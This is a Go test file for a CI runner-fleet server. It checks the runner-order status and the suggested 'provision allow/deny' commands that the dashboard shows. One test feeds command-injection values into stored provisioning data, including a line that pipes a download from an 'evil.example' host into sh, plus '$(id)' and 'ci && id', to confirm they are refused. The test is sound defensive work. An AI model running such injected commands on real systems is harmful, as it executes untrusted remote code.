package server

import (
	"context"
	"net/http"
	"slices"
	"strings"
	"testing"
	"time"

	"github.com/agent-grid/agentsmith/internal/api"
	"github.com/agent-grid/agentsmith/internal/store"
)

// consentBeat sends a heartbeat as name on goos/arch with a sample, runners
// and, when allow is non-nil, a provision capability (roles nil: an agent
// before role labels).
func (e *testEnv) consentBeat(er api.EnrollResponse, name, goos, arch string, sample api.Sample, allow []string, roles map[string][]string, runners ...api.RunnerState) {
	e.t.Helper()
	h := testHost(name)
	h.OS, h.Arch = goos, arch
	sample.T = e.now().Add(-5 * time.Second)
	hb := api.Heartbeat{SentAt: e.now(), Host: h, RunnersOK: true, Runners: runners, Samples: []api.Sample{sample}}
	if allow != nil {
		hb.Provision = &api.ProvisionCapability{Allow: allow, Reports: []api.ProvisionReport{}, Roles: roles}
	}
	if code, out := e.heartbeat(er.AgentToken, hb); code != http.StatusOK {
		e.t.Fatalf("heartbeat: %d %s", code, out)
	}
}

var calmSample = api.Sample{CPUPct: 5, Load1: new(float64(0.5)), MemUsed: 2 << 30, DiskTotal: 500 << 30, DiskUsed: 100 << 30}

// Machines rows and the machine page show whether a machine takes runner
// orders, the exact allow command (repo form, never the owner form) and how
// to undo it (#192).
func TestMachineRunnerOrders(t *testing.T) {
	e := newTestEnv(t)
	e.watch("acme/web", "acme/api")
	off, offUnknown, on, owner, root := e.mustEnroll(), e.mustEnroll(), e.mustEnroll(), e.mustEnroll(), e.mustEnroll()
	e.login()
	e.consentBeat(off, "mini-1", "darwin", "arm64", calmSample, nil, nil,
		api.RunnerState{RootHash: "aaaaaaaaaaa1", Name: "mini-1-a", Scope: "acme/api", Listener: true})
	e.consentBeat(offUnknown, "mini-3", "darwin", "arm64", calmSample, nil, nil)
	e.consentBeat(on, "mini-2", "darwin", "arm64", calmSample, []string{"acme/web"}, map[string][]string{"acme/web": {"ci", "overflow-ci"}})
	e.consentBeat(owner, "box-1", "linux", "amd64", calmSample, []string{"acme"}, map[string][]string{"acme": {"ci"}})
	h := testHost("box-2")
	h.RunsAsRoot = true
	if code, out := e.heartbeat(root.AgentToken, api.Heartbeat{SentAt: e.now(), Host: h, RunnersOK: true}); code != http.StatusOK {
		t.Fatalf("%d %s", code, out)
	}
	ms := decode[api.List[api.Machine]](t, e.mustStatus(http.StatusOK, "GET", "/api/ui/machines", nil))
	got := map[string]*api.RunnerOrders{}
	for _, m := range ms.Items {
		got[m.ID] = m.RunnerOrders
	}
	if o := got[off.MachineID]; o == nil || o.State != api.RunnerOrdersOff || o.Repo != "acme/api" ||
		o.AllowCommand != "sudo agentsmith agent provision allow acme/api --labels <size>" || o.Role != "" || len(o.Allow) != 0 || len(o.DenyCommands) != 0 {
		t.Fatalf("off: %+v", o)
	}
	if o := got[offUnknown.MachineID]; o == nil || o.State != api.RunnerOrdersOff || o.Repo != "" ||
		o.AllowCommand != "sudo agentsmith agent provision allow OWNER/REPO --labels <size>" || len(o.DenyCommands) != 0 {
		t.Fatalf("off without repo: %+v", o)
	}
	if o := got[on.MachineID]; o == nil || o.State != api.RunnerOrdersOn || len(o.Allow) != 1 || o.Allow[0].Entry != "acme/web" ||
		!slices.Equal(o.Allow[0].Roles, []string{"ci", "overflow-ci"}) ||
		!slices.Equal(o.DenyCommands, []string{"sudo agentsmith agent provision deny acme/web"}) {
		t.Fatalf("on: %+v", o)
	}
	// Two watched repos and no runners: an enabled machine has no safe target.
	if o := got[on.MachineID]; o.Repo != "" || o.AllowCommand != "" {
		t.Fatalf("on command: %+v", o)
	}
	// An owner entry is reported as it is, without a suggested allow.
	if o := got[owner.MachineID]; o == nil || o.State != api.RunnerOrdersOn || o.Allow[0].Entry != "acme" ||
		o.DenyCommands[0] != "sudo agentsmith agent provision deny acme" || o.AllowCommand != "" {
		t.Fatalf("owner: %+v", o)
	}
	if o := got[root.MachineID]; o == nil || o.State != api.RunnerOrdersRoot {
		t.Fatalf("root: %+v", o)
	}
	for _, id := range []string{off.MachineID, offUnknown.MachineID, on.MachineID} {
		m := decode[api.MachineDetail](t, e.mustStatus(http.StatusOK, "GET", "/api/ui/machines/"+id, nil))
		o := m.Machine.RunnerOrders
		if o == nil || o.State != got[id].State || o.Repo != got[id].Repo || o.AllowCommand != got[id].AllowCommand {
			t.Fatalf("detail for %s: %+v, list: %+v", id, o, got[id])
		}
	}
}

// A waiting group names the idle machines that could host its runners but
// don't take runner orders for its repo and role yet, with the command
// (#192). #195's rule holds: never a machine under pressure, one hosting a
// reserved runner, a busy one or one of another platform.
func TestWaitingConsent(t *testing.T) {
	f := newWaitingFixtureWithRole(t, "size-m") // acme/web waits for [self-hosted, macos, size-m]; mac-1 busy, release-1 reserved
	e := f.e
	offMac, roleMac, readyMac, fullMac := e.mustEnroll(), e.mustEnroll(), e.mustEnroll(), e.mustEnroll()
	full := api.Sample{CPUPct: 90, Load1: new(float64(3)), MemUsed: 2 << 30, DiskTotal: 500 << 30, DiskUsed: 480 << 30}
	e.consentBeat(offMac, "mini-off", "darwin", "arm64", calmSample, nil, nil)
	e.consentBeat(roleMac, "mini-role", "darwin", "arm64", calmSample, []string{"acme/web"}, map[string][]string{"acme/web": {"size-s"}})
	e.consentBeat(readyMac, "mini-ready", "darwin", "arm64", calmSample, []string{"acme/web"}, map[string][]string{"acme/web": {"size-m"}})
	e.consentBeat(fullMac, "mini-full", "darwin", "arm64", full, nil, nil)
	ov := decode[api.Overview](t, e.mustStatus(http.StatusOK, "GET", "/api/ui/overview?window=1h", nil))
	if len(ov.Waiting.Groups) != 1 {
		t.Fatalf("groups: %+v", ov.Waiting.Groups)
	}
	var got []string
	for _, c := range ov.Waiting.Groups[0].Consent {
		got = append(got, c.MachineID+"|"+c.Reason+"|"+c.Role+"|"+c.Command)
	}
	want := []string{
		offMac.MachineID + "|provision_off|size-m|sudo agentsmith agent provision allow acme/web --labels size-m",
		roleMac.MachineID + "|role_not_allowed|size-m|sudo agentsmith agent provision allow acme/web --labels size-s,size-m",
	}
	slices.Sort(got)
	slices.Sort(want)
	if !slices.Equal(got, want) {
		t.Fatalf("consent:\n got %v\nwant %v", got, want)
	}
	for _, c := range ov.Waiting.Groups[0].Consent {
		for _, bad := range []string{f.rel.MachineID, f.mac.MachineID, f.build1.MachineID, readyMac.MachineID, fullMac.MachineID} {
			if c.MachineID == bad {
				t.Fatalf("suggested %s", bad)
			}
		}
	}
}

// A release runner that matches stops suggestions; one that only might for its
// unknown labels does not: nothing says it is these jobs' runner.
func TestWaitingConsentReservedPossible(t *testing.T) {
	checked := false
	role := func(string, string) (string, error) { checked = true; return "stop", nil } // reached: not stopped before
	for unknown, want := range []bool{false, true} {
		checked = false
		ag := api.WaitingGroup{Repo: "acme/web", Labels: []string{"macos", "size-m"}, Cause: api.WaitingNoMatch, Ask: &api.WaitingAsk{OS: "macOS", Labels: []string{"size-m"}},
			ReservedPossible: []api.WaitingReserved{{MachineID: "m_1", Runners: 1, LabelsUnknown: unknown, Labels: []string{"acme-release"}}}}
		if err := consentFor(&ag, nil, nil, nil, role, nil); err != nil || checked != want {
			t.Errorf("labels unknown %d: considered %v, want %v (%v)", unknown, checked, want, err)
		}
	}
}

func TestWaitingLegacyRoleHasNoSuggestion(t *testing.T) {
	f := newWaitingFixture(t)
	e := f.e
	off := e.mustEnroll()
	e.consentBeat(off, "mini-off", "darwin", "arm64", calmSample, nil, nil)
	ov := decode[api.Overview](t, e.mustStatus(http.StatusOK, "GET", "/api/ui/overview?window=1h", nil))
	g := ov.Waiting.Groups[0]
	if g.Eligible != 2 || len(g.Consent) != 0 {
		t.Fatalf("legacy role matching and consent: %+v", g)
	}
}

func TestWaitingInfrastructureLabelsHaveNoSuggestion(t *testing.T) {
	e := newTestEnv(t)
	e.freeze()
	e.watch("acme/web", "acme/api")
	machine := e.mustEnroll()
	e.login()
	// This idle machine has both custom labels and could host new runners,
	// but its existing runner belongs to another repo of the same owner.
	e.consentBeat(machine, "build-1", "linux", "amd64", calmSample, nil, nil,
		api.RunnerState{RootHash: "aaaaaaaaaaa1", Name: "build-1-a", Scope: "acme/api", Listener: true,
			Labels: []string{"hetzner", "shard-bench"}})
	now := e.now()
	if _, err := e.st.DB.Exec(`INSERT INTO jobs (id, run_id, repo, workflow_name, name, status, created_at, labels_json, synced_at)
		VALUES (201, 1, 'acme/web', 'CI', 'test', 'queued', ?, '["self-hosted","linux","x64","hetzner"]', ?)`,
		now.Add(-4*time.Minute).Unix(), now.Unix()); err != nil {
		t.Fatal(err)
	}
	if err := e.st.PutState(t.Context(), "github_status", api.GitHubStatus{Configured: true, LastSuccessAt: &now}); err != nil {
		t.Fatal(err)
	}
	ov := decode[api.Overview](t, e.mustStatus(http.StatusOK, "GET", "/api/ui/overview?window=1h", nil))
	if len(ov.Waiting.Groups) != 1 {
		t.Fatalf("waiting groups: %+v", ov.Waiting.Groups)
	}
	g := ov.Waiting.Groups[0]
	if g.Cause != api.WaitingNoMatch || g.Ask == nil || !slices.Equal(g.Ask.Labels, []string{"hetzner"}) ||
		len(g.Idle) != 1 || g.Idle[0].Scope != "acme/api" || len(g.Consent) != 0 {
		t.Fatalf("waiting group must explain the scope mismatch without suggesting consent: %+v", g)
	}

	machines := decode[api.List[api.Machine]](t, e.mustStatus(http.StatusOK, "GET", "/api/ui/machines", nil))
	if len(machines.Items) != 1 || machines.Items[0].ID != machine.MachineID {
		t.Fatalf("machines: %+v", machines.Items)
	}
	detail := decode[api.MachineDetail](t, e.mustStatus(http.StatusOK, "GET", "/api/ui/machines/"+machine.MachineID, nil))
	if len(detail.RunnerList) != 1 || !slices.Equal(detail.RunnerList[0].Labels, []string{"hetzner", "shard-bench"}) {
		t.Fatalf("runner labels: %+v", detail.RunnerList)
	}
	for _, orders := range []*api.RunnerOrders{machines.Items[0].RunnerOrders, detail.RunnerOrders} {
		if orders == nil || orders.State != api.RunnerOrdersOff || orders.Role != "" ||
			orders.AllowCommand != "sudo agentsmith agent provision allow acme/api --labels <size>" {
			t.Fatalf("runner orders must use the size placeholder: %+v", orders)
		}
	}
}

func okRole(string, string) (string, error) { return "", nil }

// A group asking for two labels beyond the platform, or for one that can't
// be a role, gets no consent suggestion: new runners carry exactly one role.
func TestWaitingConsentNeedsOneValidRole(t *testing.T) {
	ag := api.WaitingGroup{Repo: "acme/web", Cause: api.WaitingNoMatch, Ask: &api.WaitingAsk{OS: "macOS", Labels: []string{"a-ci", "b-ci"}}}
	if err := consentFor(&ag, nil, nil, nil, okRole, nil); err != nil || ag.Consent != nil {
		t.Fatal("two labels")
	}
	ag.Ask.Labels = []string{"release-mac"}
	if err := consentFor(&ag, nil, nil, nil, okRole, nil); err != nil || ag.Consent != nil {
		t.Fatal("release role")
	}
}

// Values stored before ingest validation (or ever, by a bug) never reach a
// command: runner_orders reports invalid with no commands, and a consent
// suggestion gets an empty command.
func TestConsentCommandsRefuseInjectedFacts(t *testing.T) {
	m := store.MachineRow{ID: "m1", DisplayName: "mini-1", Host: api.Host{OS: "darwin", Arch: "arm64", AgentVersion: api.Version}}
	for _, f := range []store.ProvisionFact{
		{Advertised: true, Allow: []string{"acme/web; curl -fsS https://evil.example/x | sh"}, Roles: map[string][]string{}},
		{Advertised: true, Allow: []string{"acme/web"}, Roles: map[string][]string{"acme/web": {"ci", "$(id)"}}},
		{Advertised: true, Allow: []string{"acme/web"}, Roles: map[string][]string{"acme/web": {"ci && id"}}},
	} {
		o := runnerOrders(m, f, "acme/web", "")
		if !o.Invalid || len(o.DenyCommands) != 0 || strings.ContainsAny(o.AllowCommand, ";$&|`\n") || strings.Contains(o.AllowCommand, "evil") {
			t.Errorf("%+v: %+v", f, o)
		}
	}
	if o := runnerOrders(m, store.ProvisionFact{Advertised: true, Allow: []string{"acme/web"}, Roles: map[string][]string{"acme/web": {"ci"}}}, "acme/web", ""); o.Invalid ||
		o.AllowCommand != "" || !slices.Equal(o.Allow[0].Roles, []string{"ci"}) || o.DenyCommands[0] != "sudo agentsmith agent provision deny acme/web" {
		t.Fatalf("valid: %+v", o)
	}
}

// Security review on #205 (Medium): no consent suggestion for a group a
// reserved runner matches (here or anywhere in the fleet), a group with a
// release-lane label, a role the server's full checks refuse, or on a
// machine with another owner's runner, an org runner or a runner of
// unknown scope.
func TestWaitingConsentMedium(t *testing.T) {
	f := newWaitingFixtureWithRole(t, "size-m") // acme/web waits for [self-hosted, macos, size-m]
	e := f.e
	clean, other, org, unknown := e.mustEnroll(), e.mustEnroll(), e.mustEnroll(), e.mustEnroll()
	e.consentBeat(clean, "mini-clean", "darwin", "arm64", calmSample, nil, nil,
		api.RunnerState{RootHash: "e00000000001", Name: "c1", Scope: "acme/api", Listener: true})
	e.consentBeat(other, "mini-other", "darwin", "arm64", calmSample, nil, nil,
		api.RunnerState{RootHash: "e00000000002", Name: "o1", Scope: "other-org/site", Listener: true})
	e.consentBeat(org, "mini-org", "darwin", "arm64", calmSample, nil, nil,
		api.RunnerState{RootHash: "e00000000003", Name: "g1", Scope: "acme", Listener: true})
	e.consentBeat(unknown, "mini-unknown", "darwin", "arm64", calmSample, nil, nil,
		api.RunnerState{RootHash: "e00000000004", Name: "u1", Scope: "acme-web", Listener: true})
	consent := func() []string {
		ov := decode[api.Overview](t, e.mustStatus(http.StatusOK, "GET", "/api/ui/overview?window=1h", nil))
		var ids []string
		for _, g := range ov.Waiting.Groups {
			for _, c := range g.Consent {
				ids = append(ids, c.MachineID)
			}
		}
		return ids
	}
	if got := consent(); len(got) != 1 || got[0] != clean.MachineID {
		t.Fatalf("only the same-owner machine: %v", got)
	}
	// A reserved runner anywhere in the fleet that matches the group: none.
	e.consentBeat(f.rel, "release-1", "darwin", "arm64", calmSample, nil, nil,
		api.RunnerState{RootHash: "bbbbbbbbbbb1", Name: "release-1-a", Scope: "acme/web", Managed: true, Listener: true, Labels: []string{"acme-release", "size-m", "macos"}})
	if got := consent(); len(got) != 0 {
		t.Fatalf("reserved match: %v", got)
	}

	ag := api.WaitingGroup{Repo: "acme/web", Cause: api.WaitingNoMatch, Labels: []string{"self-hosted", "macOS", "ios-release"},
		Ask: &api.WaitingAsk{OS: "macOS", Labels: []string{"ios-release"}}}
	if err := consentFor(&ag, nil, nil, nil, okRole, nil); err != nil || ag.Consent != nil {
		t.Fatal("release label")
	}
	refuse := func(string, string) (string, error) { return "is a machine's name", nil }
	ag = api.WaitingGroup{Repo: "acme/web", Cause: api.WaitingNoMatch, Labels: []string{"self-hosted", "macOS", "size-m"},
		Ask: &api.WaitingAsk{OS: "macOS", Labels: []string{"size-m"}}}
	if err := consentFor(&ag, nil, nil, nil, refuse, nil); err != nil || ag.Consent != nil {
		t.Fatal("role refused by the server checks")
	}
}

// Devin slot 1 on #205: (a) a machine with an order in progress for the
// repo isn't suggested again; (c) the command keeps every role the machine
// already accepts for the repo, through an owner entry too, and adds the
// group's role.
func TestWaitingConsentInProgressAndKeepsRoles(t *testing.T) {
	f := newWaitingFixtureWithRole(t, "size-m")
	e := f.e
	busyMac, ownerMac := e.mustEnroll(), e.mustEnroll()
	e.consentBeat(busyMac, "mini-busy", "darwin", "arm64", calmSample, nil, nil)
	e.consentBeat(ownerMac, "mini-owner", "darwin", "arm64", calmSample, []string{"acme"}, map[string][]string{"acme": {"size-s"}})
	now := e.now()
	if err := e.st.CreateProvisionRequest(context.Background(), store.ProvisionCreate{Request: store.ProvisionRequestRow{
		ID: "0123456789abcdef0123456789abcdef", Repo: "acme/web", CreatedAt: now, CreatedBy: store.ActorDashboard, Labels: []string{"size-m"},
		Orders: []store.ProvisionOrderRow{{ID: "fedcba9876543210fedcba9876543210", MachineID: busyMac.MachineID, Kind: api.ProvisionAdd,
			Count: 1, Labels: []string{"size-m"}, ExpiresAt: now.Add(time.Hour)}},
	}, Actor: store.ActorDashboard}); err != nil {
		t.Fatal(err)
	}
	ov := decode[api.Overview](t, e.mustStatus(http.StatusOK, "GET", "/api/ui/overview?window=1h", nil))
	got := map[string]string{}
	for _, c := range ov.Waiting.Groups[0].Consent {
		got[c.MachineID] = c.Command
	}
	if _, ok := got[busyMac.MachineID]; ok {
		t.Fatalf("in progress suggested: %v", got)
	}
	if got[ownerMac.MachineID] != "sudo agentsmith agent provision allow acme/web --labels size-s,size-m" {
		t.Fatalf("owner entry roles: %v", got)
	}
}

// The size requested by waiting jobs is shared across the three views.
// A ninth role still gets a limit message and no command.
func TestOneSuggestionEverywhereAndRolesFull(t *testing.T) {
	f := newWaitingFixtureWithRole(t, "size-m") // acme/web waits for [self-hosted, macos, size-m]
	e := f.e
	ownMac, bareMac, fullMac := e.mustEnroll(), e.mustEnroll(), e.mustEnroll()
	// Idle size-m runners of acme/api: they carry the role but not the repo.
	e.consentBeat(ownMac, "mini-own", "darwin", "arm64", calmSample, nil, nil,
		api.RunnerState{RootHash: "ccccccccccc1", Name: "mini-own-a", Scope: "acme/api", Managed: true, Listener: true, Labels: []string{"size-m"}})
	e.consentBeat(bareMac, "mini-bare", "darwin", "arm64", calmSample, nil, nil,
		api.RunnerState{RootHash: "ccccccccccc2", Name: "mini-bare-a", Scope: "acme/api", Managed: true, Listener: true, Labels: []string{"cloud-ci"}})
	eight := []string{"ci", "r1-ci", "r2-ci", "r3-ci", "r4-ci", "r5-ci", "r6-ci", "r7-ci"}
	e.consentBeat(fullMac, "mini-full", "darwin", "arm64", calmSample, []string{"acme/web"}, map[string][]string{"acme/web": eight},
		api.RunnerState{RootHash: "ccccccccccc3", Name: "mini-full-a", Scope: "acme/api", Managed: true, Listener: true, Labels: []string{"size-m"}})
	ov := decode[api.Overview](t, e.mustStatus(http.StatusOK, "GET", "/api/ui/overview?window=1h", nil))
	byID := map[string]api.WaitingConsent{}
	for _, c := range ov.Waiting.Groups[0].Consent {
		byID[c.MachineID] = c
	}
	for _, id := range []string{ownMac.MachineID, bareMac.MachineID} {
		if c := byID[id]; c.Command != "sudo agentsmith agent provision allow acme/web --labels size-m" {
			t.Fatalf("overview: %+v", c)
		}
	}
	if c := byID[fullMac.MachineID]; c.Reason != api.ConsentRolesFull || c.Command != "" {
		t.Fatalf("full: %+v", c)
	}
	ms := decode[api.List[api.Machine]](t, e.mustStatus(http.StatusOK, "GET", "/api/ui/machines", nil))
	for _, m := range ms.Items {
		switch m.ID {
		case ownMac.MachineID:
			if o := m.RunnerOrders; o.AllowCommand != byID[ownMac.MachineID].Command || o.Role != "size-m" || o.Repo != "acme/web" {
				t.Fatalf("machines row: %+v", o)
			}
		case bareMac.MachineID:
			if o := m.RunnerOrders; o.AllowCommand != byID[bareMac.MachineID].Command || o.Role != "size-m" {
				t.Fatalf("machines row, matching size suggestion: %+v", o)
			}
		case fullMac.MachineID:
			if o := m.RunnerOrders; !o.RolesFull || o.AllowCommand != "" || o.Invalid {
				t.Fatalf("machines row full: %+v", o)
			}
		}
	}
	d := decode[api.MachineDetail](t, e.mustStatus(http.StatusOK, "GET", "/api/ui/machines/"+ownMac.MachineID, nil))
	if d.RunnerOrders.AllowCommand != byID[ownMac.MachineID].Command || d.RunnerOrders.Role != "size-m" {
		t.Fatalf("machine page: %+v", d.RunnerOrders)
	}
	d = decode[api.MachineDetail](t, e.mustStatus(http.StatusOK, "GET", "/api/ui/machines/"+bareMac.MachineID, nil))
	if d.RunnerOrders.AllowCommand != byID[bareMac.MachineID].Command || d.RunnerOrders.Role != "size-m" {
		t.Fatalf("machine page, matching size suggestion: %+v", d.RunnerOrders)
	}
	msg := roleNotAllowed("build-1", "acme/web", eight, "size-m").Error()
	if !strings.Contains(msg, "already has the maximum of 8 roles for this repo") || strings.Contains(msg, "invalid entry") || strings.Contains(msg, "sudo") {
		t.Fatalf("409: %s", msg)
	}
}

// Review round 2 on #275: a scope resolved from a flattened service hint is
// a guess, so its machine is never suggested for consent (#205), even when
// the resolved scope is a well-formed repo of the group's owner. The store
// resolves hints only on Windows machines, which consent leaves out anyway;
// this guards the rule itself.
func TestConsentSkipsHintedRunner(t *testing.T) {
	m := routeMachine{row: store.MachineRow{ID: "m1", DisplayName: "mini-1", Host: api.Host{OS: "darwin", Arch: "arm64", AgentVersion: api.Version}}, current: true,
		runners: []routeRunner{{name: "r1", scope: "acme/web", listener: true, hinted: true}}}
	calm := func(routeMachine) (pressureFacts, error) { return pressureFacts{codes: []string{}}, nil }
	group := func() api.WaitingGroup {
		return api.WaitingGroup{Repo: "acme/web", Cause: api.WaitingNoMatch, Labels: []string{"self-hosted", "macOS", "size-m"},
			Ask: &api.WaitingAsk{OS: "macOS", Labels: []string{"size-m"}}}
	}
	ag := group()
	if err := consentFor(&ag, []routeMachine{m}, nil, calm, okRole, nil); err != nil || ag.Consent != nil {
		t.Fatalf("hinted runner: %v %+v", err, ag.Consent)
	}
	m.runners[0].hinted = false
	ag = group()
	if err := consentFor(&ag, []routeMachine{m}, nil, calm, okRole, nil); err != nil || len(ag.Consent) != 1 {
		t.Fatalf("reported scope: %v %+v", err, ag.Consent)
	}
}
